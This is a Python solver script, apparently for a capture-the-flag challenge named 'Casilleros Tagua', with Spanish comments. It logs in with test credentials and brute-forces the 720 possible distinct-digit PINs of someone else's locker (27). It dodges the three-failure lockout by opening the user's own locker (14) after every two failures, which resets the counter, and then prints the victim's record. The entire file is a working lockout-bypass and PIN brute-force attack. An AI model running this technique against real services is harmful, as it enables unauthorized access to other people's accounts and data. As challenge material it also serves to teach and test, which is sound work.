#!/usr/bin/env python3
"""Solver reto cid98 «Casilleros Tagua».

Vuln: el contador de intentos fallidos de la cuenta (3 -> bloqueo de 2 min) se REINICIA cada vez que
se abre con éxito el propio casillero (14, PIN 507). Intercalando una apertura del 14 cada 2 fallos,
el bloqueo nunca se dispara y se puede recorrer el espacio del PIN del casillero 27.

El PIN del 27 tiene 3 cifras TODAS DISTINTAS (los repetidos no cuentan como intento) -> 720 candidatos.
Ritmo <= 20 req/s, una sola conexion (urllib opener reutilizado). Lectura: todo es solo consulta.
"""
import re, sys, time, itertools
import urllib.request as U, urllib.parse as P, http.cookiejar as CJ

H = sys.argv[1] if len(sys.argv) > 1 else "https://fed757272703.vpd.do"
CORREO, CLAVE = "rocio@tagua.test", "la-maleta-verde-va-atras"
MI_CASILLERO, MI_PIN = "14", "507"
OBJETIVO = "27"

jar = CJ.CookieJar()
op = U.build_opener(U.HTTPCookieProcessor(jar))
op.addheaders = [("User-Agent", "Mozilla/5.0")]

def get(path):
    return op.open(U.Request(H + path), timeout=20).read().decode("utf-8", "replace")

def post(path, data):
    try:
        return op.open(U.Request(H + path, data=P.urlencode(data).encode(), method="POST"), timeout=20)
    except U.HTTPError as e:
        return e

def csrf(path):
    return re.search(r'name="_csrf" value="([^"]+)"', get(path)).group(1)

def locked(b):
    return bool(re.search(r'bloque', b, re.I))

def login():
    post("/ingresar", {"_csrf": csrf("/ingresar"), "correo": CORREO, "clave": CLAVE})

def reset_abriendo_14():
    t = csrf(f"/casilleros/{MI_CASILLERO}")
    r = post(f"/casilleros/{MI_CASILLERO}/abrir", {"_csrf": t, "pin": MI_PIN})
    return r.read().decode()

def intentar(pin):
    t = csrf(f"/casilleros/{OBJETIVO}")
    r = post(f"/casilleros/{OBJETIVO}/abrir", {"_csrf": t, "pin": pin})
    code = getattr(r, "status", getattr(r, "code", 0))
    b = r.read().decode()
    return code, b

def es_exito(code, b):
    # exito = ficha del 27 (codigo de guarda distinto al del 14)
    m = re.search(r'Guarda ([0-9A-Za-z\-]+)', b)
    return code == 200 and m is not None, (m.group(1) if m else None)

def main():
    login()
    candidatos = ["".join(p) for p in itertools.permutations("0123456789", 3)]
    print(f"candidatos distintos: {len(candidatos)}")
    fallos = 0
    t0 = time.time()
    for i, pin in enumerate(candidatos):
        if fallos >= 2:
            reset_abriendo_14()
            fallos = 0
        code, b = intentar(pin)
        if locked(b):
            # no deberia pasar; si pasa, esperar el bloqueo y reiniciar
            print(f"[{i}] pin={pin} BLOQUEADO inesperado; esperando 125s")
            time.sleep(125)
            login(); reset_abriendo_14(); fallos = 0
            code, b = intentar(pin)
        ok, guarda = es_exito(code, b)
        if ok:
            dt = time.time() - t0
            print(f"\n*** PIN ENCONTRADO: {pin}  (en {i+1} intentos, {dt:.1f}s) ***")
            print(f"*** CODIGO DE FICHA (MARCA): {guarda} ***")
            open(f"/tmp/cid98_ficha_27.html", "w").write(b)
            m = re.search(r'<main.*?</main>', b, re.S)
            txt = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', m.group(0) if m else b)).strip()
            print("FICHA 27:", txt[:800])
            return 0
        fallos += 1
        time.sleep(0.05)
        if i % 60 == 0:
            print(f"[{i}] probando... ult={pin} fallos={fallos} t={time.time()-t0:.0f}s")
    print("NO ENCONTRADO (revisar hipotesis)")
    return 1

if __name__ == "__main__":
    sys.exit(main())
